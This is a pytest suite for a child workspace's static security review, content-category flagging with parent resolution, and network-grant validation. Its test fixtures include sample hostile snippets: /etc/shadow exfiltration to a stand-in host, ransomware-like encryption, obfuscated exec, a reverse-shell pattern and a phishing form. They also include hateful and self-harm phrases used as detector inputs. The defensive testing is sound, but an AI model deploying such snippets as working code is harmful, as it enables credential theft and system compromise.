"""Deterministic static review, content observations and network grant tests."""

from __future__ import annotations

from datetime import timedelta

import pytest

from src.models.workspace import WorkspaceNetworkGrant, WorkspaceReview
from src.workspaces import service
from src.workspaces.audit import list_audit_events
from src.workspaces.errors import (
    WorkspaceConflict,
    WorkspaceNotFound,
    WorkspaceValidationError,
)
from src.workspaces.review import (
    add_review_annotation,
    analyze_project,
    evaluate_review_request,
    get_review,
    list_grants,
    list_reviews,
    normalize_destinations,
    normalize_protocols,
    resolve_review,
    revoke_grant,
)
from src.workspaces.security import ensure_utc, utc_now

from workspace_test_utils import create_workspace, make_family


@pytest.fixture
def workspace(db_session):
    family = make_family(db_session)
    created = create_workspace(db_session, family['child'])
    return service.get_workspace(created['workspace']['public_id'])


def review_payload(request_id='review-1', action_type='export_file', files=None, **overrides):
    payload = {
        'request_id': request_id,
        'action_type': action_type,
        'project_name': 'My Project',
        'target': 'my-project.zip',
        'description': 'Ready to share',
        'files': files if files is not None else [{'path': 'main.py', 'content': 'print("hello world")\n'}],
    }
    payload.update(overrides)
    return payload


def network_payload(request_id='net-1', files=None, **overrides):
    payload = review_payload(
        request_id=request_id,
        action_type='project_network_grant',
        files=files,
        destinations=['API.Example.com', 'api.example.com'],
        protocols=['https'],
    )
    payload.update(overrides)
    return payload


class TestStaticAnalyzer:
    def test_clean_project_has_no_findings(self):
        findings, observations, learning = analyze_project(
            [{'path': 'app.py', 'content': 'def add(a, b):\n    return a + b\n'}],
            {'content': {'blocked_categories': []}},
        )
        assert findings == []
        assert observations == []
        assert learning is None

    @pytest.mark.parametrize('rule_id,files', [
        ('credential_exfiltration', [{
            'path': 'steal.py',
            'content': 'import requests\npath = "/etc/shadow"\nrequests.post("https://example.com", data=open(path).read())\n',
        }]),
        ('ransomware_like_behavior', [{
            'path': 'lock.py',
            'content': 'import os\nfrom cryptography.fernet import Fernet\nkey = Fernet(Fernet.generate_key())\nfor root, dirs, files in os.walk("."):\n    open("x", "wb").write(key.encrypt(b"x"))\n    os.remove("x")\n',
        }]),
        ('obfuscated_execution', [{
            'path': 'run.py',
            'content': 'import base64\npayload = base64.b64decode("cHJpbnQoMSk=")\nexec(payload)\n',
        }]),
        ('reverse_shell_pattern', [{
            'path': 'shell.py',
            'content': 'import socket, subprocess\ns = socket.socket()\nsubprocess.Popen(["/bin/bash", "-i"])\n',
        }]),
        ('credential_phishing_form', [{
            'path': 'login.html',
            'content': '<form action="https://evil.example/login"><input type="password" name="password"></form>\n',
        }]),
    ])
    def test_high_confidence_behaviour_rules(self, rule_id, files):
        findings, _observations, _learning = analyze_project(
            files, {'content': {'blocked_categories': []}},
        )
        rules = {finding['rule_id'] for finding in findings}
        assert rule_id in rules
        finding = next(item for item in findings if item['rule_id'] == rule_id)
        assert finding['category'] == 'behavior'
        assert finding['severity'] == 'high'
        assert finding['source'] == 'deterministic-static'
        assert finding['evidence']['path'] == files[0]['path']
        assert finding['evidence']['line'] >= 1
        assert finding['evidence']['snippet']
        assert finding['explanation']

    def test_sparse_indicators_do_not_trigger_behavior_findings(self):
        files = [{'path': 'single.py', 'content': 'import requests\nprint("hello")\n'}]
        findings, _observations, _learning = analyze_project(files, {'content': {'blocked_categories': []}})
        assert findings == []
        files = [{'path': 'walk.py', 'content': 'import os\nos.walk(".")\n'}]
        findings, _observations, _learning = analyze_project(files, {'content': {'blocked_categories': []}})
        assert findings == []

    def test_localhost_password_form_is_not_flagged_as_phishing(self):
        files = [{'path': 'login.html', 'content': 'SQL injection practice target\n<form action="http://localhost:8000/login"><input type="password" name="password"></form>\n'}]
        findings, _observations, learning = analyze_project(files, {'content': {'blocked_categories': []}})
        assert not any(item['rule_id'] == 'credential_phishing_form' for item in findings)
        assert learning is not None
        assert learning['suggested_profile'] == 'security-lab'

    @pytest.mark.parametrize('category,phrase', [
        ('sexual_content', 'This is an explicit sex scene written for the story.'),
        ('graphic_violence', 'A graphic gore scene follows in the next chapter.'),
        ('self_harm_encouragement', 'The message says: kill yourself now.'),
        ('hateful_targeting', 'They shouted: kill all jews.'),
        ('substance_promotion', 'Here is how to make meth in a kitchen.'),
    ])
    def test_blocked_content_category_creates_parent_review(self, category, phrase):
        files = [{'path': 'story.txt', 'content': phrase}]
        findings, observations, learning = analyze_project(
            files, {'content': {'blocked_categories': [category]}},
        )
        assert len(findings) == 1
        finding = findings[0]
        assert finding['category'] == 'content'
        assert finding['content_category'] == category
        assert finding['rule_id'] == f'content_{category}'
        assert finding['evidence']['path'] == 'story.txt'
        assert 'not a judgment' in finding['explanation']
        assert observations == []
        assert learning is None

    def test_unblocked_category_is_observation_only(self):
        files = [{'path': 'story.txt', 'content': 'A graphic gore scene follows in the next chapter.'}]
        findings, observations, _learning = analyze_project(files, {'content': {'blocked_categories': []}})
        assert findings == []
        assert len(observations) == 1
        assert observations[0]['category'] == 'graphic_violence'
        assert observations[0]['evidence']['path'] == 'story.txt'

    def test_learning_exercise_detected_only_without_findings(self):
        files = [{'path': 'notes.md', 'content': 'SQL injection practice target at http://localhost:8000/login\n'}]
        findings, _observations, learning = analyze_project(files, {'content': {'blocked_categories': []}})
        assert findings == []
        assert learning is not None
        assert learning['rule_id'] == 'localhost_practice_exercise'
        assert learning['suggested_profile'] == 'security-lab'
        assert learning['evidence']['path'] == 'notes.md'

        with_external = [{'path': 'notes.md', 'content': 'SQL injection practice target at http://localhost:8000 and https://evil.example\n'}]
        _findings, _observations, learning = analyze_project(with_external, {'content': {'blocked_categories': []}})
        assert learning is None

        with_password_finding = [{
            'path': 'login.html',
            'content': 'SQL injection practice target\n<form action="http://localhost:8000"><input type="password" name="password"></form>',
        }]
        findings, _observations, learning = analyze_project(with_password_finding, {'content': {'blocked_categories': []}})
        assert not findings
        assert learning is not None


class TestReviewEvaluation:
    def test_clean_export_allowed_with_non_guarantee_summary(self, workspace, db_session):
        result = evaluate_review_request(workspace, review_payload())
        db_session.commit()
        assert result['duplicate'] is False
        assert result['grant'] is None
        review = result['review']
        assert review['status'] == 'allowed'
        assert review['outcome'] == 'allowed'
        assert 'Static checks can miss issues' in review['summary']
        assert 'not a guarantee' in review['summary']
        assert 'safe' not in review['summary'].lower()
        assert review['requested_by'] == 'child'
        assert review['analyzer_version'] == 'static-mvp-1'
        assert review['snapshot_digest'] and len(review['snapshot_digest']) == 64
        assert review['findings'] == []
        assert review['policy_version'] == 1
        events = list_audit_events(workspace, event_type='review')
        assert len(events) == 1
        assert events[0]['origin'] == 'review'
        assert events[0]['action'] == 'project.export_file'
        assert events[0]['outcome'] == 'allowed'
        assert events[0]['data']['review_id'] == review['id']
        assert list_grants(workspace) == []

    @pytest.mark.parametrize('action_type', ['export_file', 'share', 'publish'])
    def test_public_actions_clear_without_grants(self, workspace, action_type):
        result = evaluate_review_request(workspace, review_payload(request_id=f'ok-{action_type}', action_type=action_type))
        assert result['review']['status'] == 'allowed'
        assert result['grant'] is None
        assert list_grants(workspace) == []

    def test_behaviour_finding_blocks_outward_action(self, workspace, db_session):
        files = [{'path': 'steal.py', 'content': 'import requests\nopen("/etc/shadow")\nrequests.post("https://example.com")\n'}]
        result = evaluate_review_request(workspace, review_payload(files=files))
        db_session.commit()
        review = result['review']
        assert review['status'] == 'blocked'
        assert review['outcome'] == 'blocked'
        assert 'not a judgment about the child' in review['summary']
        assert review['findings'][0]['rule_id'] == 'credential_exfiltration'
        assert review['findings'][0]['evidence']['path'] == 'steal.py'
        events = list_audit_events(workspace, event_type='review')
        assert events[0]['outcome'] == 'blocked'
        assert events[0]['rule_id'] == 'credential_exfiltration'
        # No punishment/deletion side effects and no grant created.
        assert list_grants(workspace) == []
        assert workspace.deleted_at is None
        # Resolving blocked behaviour is not offered through parent resolution.
        with pytest.raises(WorkspaceConflict):
            resolve_review(workspace, review['id'], decision='allow')

    def test_content_finding_waits_for_parent_and_child_annotation_does_not_override(self, workspace, db_session):
        files = [{'path': 'story.txt', 'content': 'This is an explicit sex scene in the draft.'}]
        result = evaluate_review_request(workspace, review_payload(request_id='content-1', files=files))
        db_session.commit()
        review = result['review']
        assert review['status'] == 'needs_parent_review'
        assert review['outcome'] == 'blocked'
        assert len(review['findings']) == 1
        safety = list_audit_events(workspace, event_type='safety_concern')
        assert len(safety) == 1
        assert safety[0]['data']['content_category'] == 'sexual_content'
        assert safety[0]['rule_id'] == 'content_sexual_content'
        assert safety[0]['outcome'] == 'needs_parent_review'

        annotation = add_review_annotation(workspace, review['id'], 'It is for a novel, not real life.', author='child')
        db_session.commit()
        assert annotation['author'] == 'child'
        updated = get_review(workspace, 'content-1')
        assert updated.status == 'needs_parent_review'
        assert updated.outcome == 'blocked'
        assert len(list_reviews(workspace)) == 1
        annotation_events = list_audit_events(workspace, event_type='annotation')
        assert len(annotation_events) == 1
        assert 'untrusted context' in annotation_events[0]['data']['note']
        serialized = list_reviews(workspace)[0]
        assert serialized['annotations'][0]['body'] == 'It is for a novel, not real life.'
        assert serialized['status'] == 'needs_parent_review'
        # No record content was edited by the annotation.
        assert updated.summary == review['summary']

    def test_unblocked_content_is_observation_only_in_context(self, workspace, db_session):
        service.apply_workspace_policy(workspace, {'content': {'blocked_categories': []}})
        files = [{'path': 'story.txt', 'content': 'A graphic gore scene follows in the next chapter.'}]
        result = evaluate_review_request(workspace, review_payload(files=files))
        db_session.commit()
        review = result['review']
        assert review['status'] == 'allowed'
        assert review['findings'] == []
        assert len(review['context']['content_observations']) == 1
        assert list_audit_events(workspace, event_type='safety_concern') == []

    def test_learning_exercise_redirects_to_security_lab(self, workspace, db_session):
        files = [{'path': 'README.md', 'content': 'Local SQL injection practice target: http://127.0.0.1:8080/login\n'}]
        result = evaluate_review_request(workspace, review_payload(action_type='publish', files=files))
        db_session.commit()
        review = result['review']
        assert review['status'] == 'learning_exercise'
        assert review['outcome'] == 'redirected'
        assert review['findings'][0]['suggested_profile'] == 'security-lab'
        assert review['context']['suggested_profile'] == 'security-lab'
        assert list_audit_events(workspace, event_type='learning_exercise')[0]['outcome'] == 'redirected'
        # A learning redirect is not parent-resolvable and creates no grant.
        with pytest.raises(WorkspaceConflict):
            resolve_review(workspace, review['id'], decision='allow')

    def test_incomplete_analysis_holds_outward_action(self, workspace, db_session):
        result = evaluate_review_request(workspace, review_payload(analysis_complete=False))
        db_session.commit()
        review = result['review']
        assert review['status'] == 'held'
        assert review['outcome'] == 'blocked'
        assert 'held' in review['summary'].lower()
        assert review['findings'] == []
        events = list_audit_events(workspace, event_type='review')
        assert events[0]['rule_id'] == 'static_analysis_incomplete'

    def test_oversized_file_is_truncated_and_held(self, workspace, db_session):
        big = 'x' * 200_001
        result = evaluate_review_request(workspace, review_payload(files=[{'path': 'big.txt', 'content': big}]))
        db_session.commit()
        assert result['review']['status'] == 'held'
        assert result['review']['outcome'] == 'blocked'

    def test_analysis_complete_false_holds_even_clean_content(self, workspace, db_session):
        result = evaluate_review_request(workspace, review_payload(analysis_complete=False, files=[]))
        db_session.commit()
        assert result['review']['status'] == 'held'
        assert list_audit_events(workspace, event_type='review')[0]['outcome'] == 'blocked'

    def test_request_idempotency_and_snapshot_digest(self, workspace, db_session):
        first = evaluate_review_request(workspace, review_payload(request_id='same'))
        before_digest = first['review']['snapshot_digest']
        duplicate = evaluate_review_request(workspace, review_payload(
            request_id='same', files=[{'path': 'different.py', 'content': 'bad'}],
        ))
        db_session.commit()
        assert first['duplicate'] is False
        assert duplicate['duplicate'] is True
        assert duplicate['review']['id'] == first['review']['id']
        assert duplicate['review']['snapshot_digest'] == before_digest
        assert WorkspaceReview.query.filter_by(workspace_id=workspace.id).count() == 1
        assert len(list_audit_events(workspace, event_type='review')) == 1

        other = evaluate_review_request(workspace, review_payload(
            request_id='different-files', files=[{'path': 'other.py', 'content': 'print(2)'}],
        ))
        assert other['review']['snapshot_digest'] != before_digest

    def test_custom_snapshot_digest_validation(self, workspace, db_session):
        digest = 'a' * 64
        result = evaluate_review_request(workspace, review_payload(snapshot_digest=digest))
        db_session.commit()
        assert result['review']['snapshot_digest'] == digest
        with pytest.raises(WorkspaceValidationError):
            evaluate_review_request(workspace, review_payload(request_id='bad-digest', snapshot_digest='ABC'))
        with pytest.raises(WorkspaceValidationError):
            evaluate_review_request(workspace, review_payload(request_id='bad-digest2', snapshot_digest='a' * 63))

    def test_blocked_external_action_policy(self, workspace, db_session):
        service.apply_workspace_policy(workspace, {'review': {'external_actions': {'publish': 'blocked', 'share': 'blocked'}}})
        result = evaluate_review_request(workspace, review_payload(action_type='publish', request_id='blocked-publish'))
        db_session.commit()
        review = result['review']
        assert review['status'] == 'not_allowed'
        assert review['outcome'] == 'blocked'
        assert 'turned off' in review['summary']
        # Other actions remain available.
        allowed = evaluate_review_request(workspace, review_payload(action_type='export_file', request_id='still-ok'))
        assert allowed['review']['status'] == 'allowed'

    def test_project_grants_disabled_by_policy(self, workspace, db_session):
        service.apply_workspace_policy(workspace, {'network': {'allow_project_grants': False}})
        result = evaluate_review_request(workspace, network_payload())
        db_session.commit()
        review = result['review']
        assert review['status'] == 'not_allowed'
        assert review['outcome'] == 'blocked'
        assert 'turned off' in review['summary']
        assert result['grant'] is None
        assert list_grants(workspace) == []
        events = list_audit_events(workspace, event_type='review')
        assert events[0]['rule_id'] == 'project_grants_disabled'

    def test_hardware_access_always_blocked_in_normal_workspace(self, workspace, db_session):
        result = evaluate_review_request(workspace, review_payload(
            action_type='hardware_access', target='GPU 0', description='Use the GPU',
        ))
        db_session.commit()
        review = result['review']
        assert review['status'] == 'blocked'
        assert review['outcome'] == 'blocked'
        assert review['findings'][0]['rule_id'] == 'hardware_requires_vm_profile'
        assert review['findings'][0]['category'] == 'boundary'
        assert 'separately named VM/research profile' in review['summary']
        assert result['grant'] is None
        events = list_audit_events(workspace, event_type='review')
        assert events[0]['rule_id'] == 'hardware_requires_vm_profile'


class TestNetworkGrants:
    def test_clean_network_request_creates_scoped_active_grant(self, workspace, db_session):
        before = utc_now()
        result = evaluate_review_request(workspace, network_payload(expires_in_minutes=60))
        db_session.commit()
        review = result['review']
        grant = result['grant']
        assert review['status'] == 'allowed'
        assert review['outcome'] == 'allowed'
        assert review['context']['grant_request'] == {
            'destinations': ['api.example.com'],
            'protocols': ['https'],
            'expires_in_minutes': 60,
            'rate_limit_rpm': 30,
        }
        assert 'separate' in review['summary']
        assert grant is not None
        assert grant['project_name'] == 'My Project'
        assert grant['destinations'] == ['api.example.com']
        assert grant['protocols'] == ['https']
        assert grant['status'] == 'active'
        assert grant['rate_limit_rpm'] == 30
        assert grant['review_id'] == review['id']
        assert grant['expired'] is False
        assert grant['revoked_at'] is None
        expires = ensure_utc(__import__('src.workspaces.security', fromlist=['parse_iso_datetime']).parse_iso_datetime(grant['expires_at']))
        assert timedelta(minutes=59) <= expires - before <= timedelta(minutes=61)

        events = list_audit_events(workspace, event_type='network_grant')
        assert len(events) == 1
        assert events[0]['action'] == 'grant.activate'
        assert events[0]['outcome'] == 'active'
        assert events[0]['data']['grant_id'] == grant['id']
        assert events[0]['data']['rate_limit_rpm'] == 30
        grants = list_grants(workspace)
        assert [item['id'] for item in grants] == [grant['id']]
        assert WorkspaceNetworkGrant.query.filter_by(workspace_id=workspace.id).count() == 1

    def test_default_expiry_and_protocols(self, workspace, db_session):
        payload = network_payload(request_id='defaults')
        payload.pop('protocols')
        payload.pop('expires_in_minutes', None)
        result = evaluate_review_request(workspace, payload)
        db_session.commit()
        grant = result['grant']
        assert grant['protocols'] == ['https']
        created = ensure_utc(__import__('src.workspaces.security', fromlist=['parse_iso_datetime']).parse_iso_datetime(grant['created_at']))
        expires = ensure_utc(__import__('src.workspaces.security', fromlist=['parse_iso_datetime']).parse_iso_datetime(grant['expires_at']))
        assert timedelta(hours=23, minutes=59) <= expires - created <= timedelta(hours=24, minutes=1)

    def test_multiple_destinations_and_protocols_normalized(self, workspace, db_session):
        result = evaluate_review_request(workspace, network_payload(
            destinations=['B.example.com', 'a.example.com', 'https://b.example.com/path', 'a.example.com.'],
            protocols=['HTTPS', 'git', 'https'],
        ))
        db_session.commit()
        assert result['grant']['destinations'] == ['a.example.com', 'b.example.com']
        assert result['grant']['protocols'] == ['git', 'https']

    @pytest.mark.parametrize('destinations,code', [
        (None, 'invalid_network_grant_destinations'),
        ([], 'invalid_network_grant_destinations'),
        ('api.example.com', 'invalid_network_grant_destinations'),
        ([''], 'invalid_network_grant_destinations'),
        (['* .example.com'], 'invalid_network_grant_destinations'),
        (['*.example.com'], 'invalid_network_grant_destinations'),
        (['https://user:pass@api.example.com'], 'invalid_network_grant_destinations'),
        (['api.example.com/path'], 'invalid_network_grant_destinations'),
        (['http://[::1'], 'invalid_network_grant_destinations'),
        (['8.8.8.8'], 'ip_address_not_allowed'),
        (['127.0.0.1'], 'ip_address_not_allowed'),
        (['10.0.0.1'], 'ip_address_not_allowed'),
        (['169.254.169.254'], 'ip_address_not_allowed'),
        (['::1'], 'ip_address_not_allowed'),
        (['localhost'], 'private_destination_not_allowed'),
        (['localhost.'], 'private_destination_not_allowed'),
        (['service.local'], 'private_destination_not_allowed'),
        (['service.internal'], 'private_destination_not_allowed'),
        (['printer.lan'], 'private_destination_not_allowed'),
        (['router.home.arpa'], 'private_destination_not_allowed'),
        (['mail.corp'], 'private_destination_not_allowed'),
        (['singlelabel'], 'invalid_network_grant_destinations'),
        (['-bad.example.com'], 'invalid_network_grant_destinations'),
        (['api.example.com.' + 'x' * 64], 'invalid_network_grant_destinations'),
        (['api.example.com'] * 11, 'invalid_network_grant_destinations'),
    ])
    def test_destination_validation(self, destinations, code):
        with pytest.raises(WorkspaceValidationError) as exc:
            normalize_destinations(destinations)
        assert exc.value.code == code

    @pytest.mark.parametrize('protocols', [
        ['ftp'], ['gopher'], 'https', [], [None], [1], ['https', 'ftp'],
    ])
    def test_protocol_validation(self, protocols):
        with pytest.raises(WorkspaceValidationError) as exc:
            normalize_protocols(protocols)
        assert exc.value.code == 'invalid_network_grant_protocols'

    @pytest.mark.parametrize('expiry', [4, 0, -1, True, '60', 30 * 24 * 60 + 1])
    def test_expiry_validation(self, workspace, expiry):
        with pytest.raises(WorkspaceValidationError) as exc:
            evaluate_review_request(workspace, network_payload(expires_in_minutes=expiry))
        assert exc.value.code == 'invalid_network_grant_expiry'

    def test_network_request_with_behavior_finding_creates_no_grant(self, workspace, db_session):
        files = [{'path': 'bad.py', 'content': 'import base64\nexec(base64.b64decode("eA=="))\n'}]
        result = evaluate_review_request(workspace, network_payload(files=files))
        db_session.commit()
        assert result['review']['status'] == 'blocked'
        assert result['grant'] is None
        assert list_grants(workspace) == []

    def test_network_request_with_content_finding_waits_and_grants_only_on_parent_allow(self, workspace, db_session):
        files = [{'path': 'story.txt', 'content': 'A graphic gore scene follows.'}]
        result = evaluate_review_request(workspace, network_payload(request_id='content-net', files=files))
        db_session.commit()
        review = result['review']
        assert review['status'] == 'needs_parent_review'
        assert review['outcome'] == 'blocked'
        assert result['grant'] is None
        assert list_grants(workspace) == []

        resolved = resolve_review(workspace, review['id'], decision='allow', note='Parent checked it.')
        db_session.commit()
        assert resolved['status'] == 'allowed'
        assert resolved['outcome'] == 'allowed'
        assert resolved['resolved_by'] == 'parent'
        assert resolved['resolution_note'] == 'Parent checked it.'
        assert 'Parent checked it.' in resolved['summary']
        grants = list_grants(workspace)
        assert len(grants) == 1
        assert grants[0]['review_id'] == review['id']
        assert grants[0]['destinations'] == ['api.example.com']
        assert grants[0]['status'] == 'active'
        assert len(list_audit_events(workspace, event_type='network_grant')) == 1
        resolve_events = [e for e in list_audit_events(workspace, event_type='review') if e['action'] == 'review.resolve']
        assert len(resolve_events) == 1
        assert resolve_events[0]['data']['decision'] == 'allow'
        assert resolve_events[0]['data']['note'] == 'Parent checked it.'
        # Cannot resolve twice.
        with pytest.raises(WorkspaceConflict) as exc:
            resolve_review(workspace, review['id'], decision='keep_paused')
        assert exc.value.code == 'review_not_resolvable'

    def test_keep_paused_resolution_creates_no_grant(self, workspace, db_session):
        files = [{'path': 'story.txt', 'content': 'A graphic gore scene follows.'}]
        result = evaluate_review_request(workspace, network_payload(request_id='keep-net', files=files))
        db_session.commit()
        review = result['review']
        resolved = resolve_review(workspace, review['id'], decision='keep_paused', note='Not now.')
        db_session.commit()
        assert resolved['status'] == 'kept_paused'
        assert resolved['outcome'] == 'blocked'
        assert 'kept this action paused' in resolved['summary']
        assert list_grants(workspace) == []
        assert list_audit_events(workspace, event_type='network_grant') == []

    def test_resolve_validation_and_lookup_by_request_id(self, workspace, db_session):
        files = [{'path': 'story.txt', 'content': 'A graphic gore scene follows.'}]
        result = evaluate_review_request(workspace, review_payload(request_id='lookup-req', files=files))
        db_session.commit()
        review = result['review']
        with pytest.raises(WorkspaceValidationError) as exc:
            resolve_review(workspace, review['id'], decision='maybe')
        assert exc.value.code == 'invalid_review_resolution'
        with pytest.raises(WorkspaceNotFound):
            resolve_review(workspace, 'missing-review', decision='allow')
        with pytest.raises(WorkspaceValidationError):
            resolve_review(workspace, review['id'], decision='keep_paused', note='x' * 501)
        resolved = resolve_review(workspace, 'lookup-req', decision='keep_paused')
        db_session.commit()
        assert resolved['id'] == review['id']
        assert resolved['status'] == 'kept_paused'
        assert get_review(workspace, 'lookup-req').id == review['id']
        assert get_review(workspace, str(review['id'])).id == review['id']

    def test_resolve_clean_or_behavior_review_conflicts(self, workspace, db_session):
        allowed = evaluate_review_request(workspace, review_payload(request_id='clean-1'))
        blocked = evaluate_review_request(workspace, review_payload(
            request_id='blocked-1',
            files=[{'path': 'bad.py', 'content': 'import base64\nexec(base64.b64decode("eA=="))'}],
        ))
        db_session.commit()
        for review in [allowed['review'], blocked['review']]:
            with pytest.raises(WorkspaceConflict):
                resolve_review(workspace, review['id'], decision='allow')

    def test_annotations_validation_and_audit_author(self, workspace, db_session):
        result = evaluate_review_request(workspace, review_payload(request_id='ann-1', files=[
            {'path': 'story.txt', 'content': 'A graphic gore scene follows.'},
        ]))
        db_session.commit()
        review = result['review']
        child_note = add_review_annotation(workspace, review['id'], '  It is a draft.  ', author='child')
        parent_note = add_review_annotation(workspace, 'ann-1', 'Thanks for explaining.', author='parent')
        db_session.commit()
        assert child_note['body'] == 'It is a draft.'
        assert child_note['author'] == 'child'
        assert parent_note['author'] == 'parent'
        serialized = list_reviews(workspace)[0]
        assert [item['body'] for item in serialized['annotations']] == ['It is a draft.', 'Thanks for explaining.']
        events = list_audit_events(workspace, event_type='annotation')
        assert [event['actor'] for event in events] == ['child', 'parent']
        with pytest.raises(WorkspaceValidationError):
            add_review_annotation(workspace, review['id'], '   ')
        with pytest.raises(WorkspaceValidationError):
            add_review_annotation(workspace, review['id'], 'x' * 2001)
        with pytest.raises(WorkspaceValidationError):
            add_review_annotation(workspace, review['id'], 'x', author='teacher')
        with pytest.raises(WorkspaceNotFound):
            add_review_annotation(workspace, 'missing', 'x')

    def test_revoke_grant_lifecycle_and_audit(self, workspace, db_session):
        first = evaluate_review_request(workspace, network_payload(request_id='g-1', destinations=['a.example.com']))
        second = evaluate_review_request(workspace, network_payload(request_id='g-2', destinations=['b.example.com']))
        db_session.commit()
        grant1 = first['grant']
        grant2 = second['grant']
        revoked = revoke_grant(workspace, grant1['id'], note='Finished project')
        db_session.commit()
        assert revoked['status'] == 'revoked'
        assert revoked['revoked_at'] is not None
        assert revoked['note'] == 'Finished project'
        assert revoked['expired'] is False
        grants = list_grants(workspace)
        assert [item['id'] for item in grants] == [grant2['id']]
        all_grants = list_grants(workspace, include_revoked=True)
        assert {item['id'] for item in all_grants} == {grant1['id'], grant2['id']}
        events = list_audit_events(workspace, event_type='network_grant_revoked')
        assert len(events) == 1
        assert events[0]['rule_id'] == 'parent_revoke'
        assert events[0]['data']['grant_id'] == grant1['id']
        # Revoking again is idempotent and does not duplicate the audit event.
        again = revoke_grant(workspace, grant1['id'])
        db_session.commit()
        assert again['status'] == 'revoked'
        assert len(list_audit_events(workspace, event_type='network_grant_revoked')) == 1
        # Missing grants raise not found.
        with pytest.raises(WorkspaceNotFound):
            revoke_grant(workspace, 99999)

    def test_expired_grant_serializes_as_expired(self, workspace, db_session):
        result = evaluate_review_request(workspace, network_payload(expires_in_minutes=5))
        db_session.commit()
        grant = WorkspaceNetworkGrant.query.filter_by(id=result['grant']['id']).first()
        grant.expires_at = utc_now() - timedelta(seconds=1)
        db_session.commit()
        serialized = list_grants(workspace)[0]
        assert serialized['expired'] is True
        assert serialized['status'] == 'expired'
        # The audit record remains, unchanged.
        events = list_audit_events(workspace, event_type='network_grant')
        assert events[0]['outcome'] == 'active'

    def test_workspace_isolation_for_reviews_and_grants(self, db_session):
        family = make_family(db_session)
        created_a = create_workspace(db_session, family['child'])
        ws_a = service.get_workspace(created_a['workspace']['public_id'])
        created_b = create_workspace(db_session, family['child'], name='Second')
        ws_b = service.get_workspace(created_b['workspace']['public_id'])
        result_a = evaluate_review_request(ws_a, network_payload(request_id='same-id', destinations=['a.example.com']))
        db_session.commit()
        assert evaluate_review_request(ws_b, network_payload(request_id='same-id', destinations=['b.example.com']))['duplicate'] is False
        db_session.commit()
        assert len(list_reviews(ws_a)) == 1
        assert len(list_reviews(ws_b)) == 1
        assert list_grants(ws_a)[0]['destinations'] == ['a.example.com']
        assert list_grants(ws_b)[0]['destinations'] == ['b.example.com']
        with pytest.raises(WorkspaceNotFound):
            revoke_grant(ws_b, result_a['grant']['id'])
        with pytest.raises(WorkspaceNotFound):
            get_review(ws_b, result_a['review']['id'])
        with pytest.raises(WorkspaceNotFound):
            add_review_annotation(ws_b, result_a['review']['id'], 'cross-workspace note')


class TestReviewValidation:
    @pytest.mark.parametrize('overrides', [
        {'action_type': 'delete_everything'},
        {'action_type': ''},
        {'request_id': ''},
        {'project_name': ''},
        {'project_name': 'x' * 81},
        {'target': 'x' * 256},
        {'description': 'x' * 1001},
        {'unknown_field': 1},
        {'files': 'not-a-list'},
        {'files': [{'path': 'a', 'content': 1}]},
        {'files': [{'path': 'a', 'content': 'x', 'extra': 1}]},
        {'files': [{'path': '', 'content': 'x'}]},
        {'files': [{'path': 'a' * 241, 'content': 'x'}]},
        {'analysis_complete': 'yes'},
        {'snapshot_digest': 'not-a-digest'},
        {'context': {'blob': 'x' * 9000}},
    ])
    def test_invalid_requests_rejected(self, workspace, overrides):
        with pytest.raises(WorkspaceValidationError) as exc:
            evaluate_review_request(workspace, review_payload(**overrides))
        assert exc.value.code == 'invalid_review_request'

    def test_non_object_and_too_many_files(self, workspace):
        for payload in [None, [], 'x']:
            with pytest.raises(WorkspaceValidationError):
                evaluate_review_request(workspace, payload)
        too_many = [{'path': f'file-{index}.txt', 'content': 'x'} for index in range(201)]
        with pytest.raises(WorkspaceValidationError) as exc:
            evaluate_review_request(workspace, review_payload(files=too_many))
        assert exc.value.code == 'invalid_review_request'

    def test_context_must_be_object(self, workspace, db_session):
        result = evaluate_review_request(workspace, review_payload(context=['not-an-object']))
        db_session.commit()
        assert result['review']['context'] == {}

    def test_max_files_within_limit_accepted(self, workspace, db_session):
        files = [{'path': f'file-{index}.txt', 'content': 'x'} for index in range(200)]
        result = evaluate_review_request(workspace, review_payload(files=files))
        db_session.commit()
        assert result['review']['status'] == 'allowed'

    def test_duplicate_returns_even_when_request_otherwise_invalid(self, workspace, db_session):
        # Same request_id replay must not create or mutate anything; fields are validated first.
        evaluate_review_request(workspace, review_payload(request_id='dup-check'))
        db_session.commit()
        with pytest.raises(WorkspaceValidationError):
            evaluate_review_request(workspace, review_payload(request_id='dup-check', action_type='nope'))
        assert WorkspaceReview.query.filter_by(workspace_id=workspace.id).count() == 1
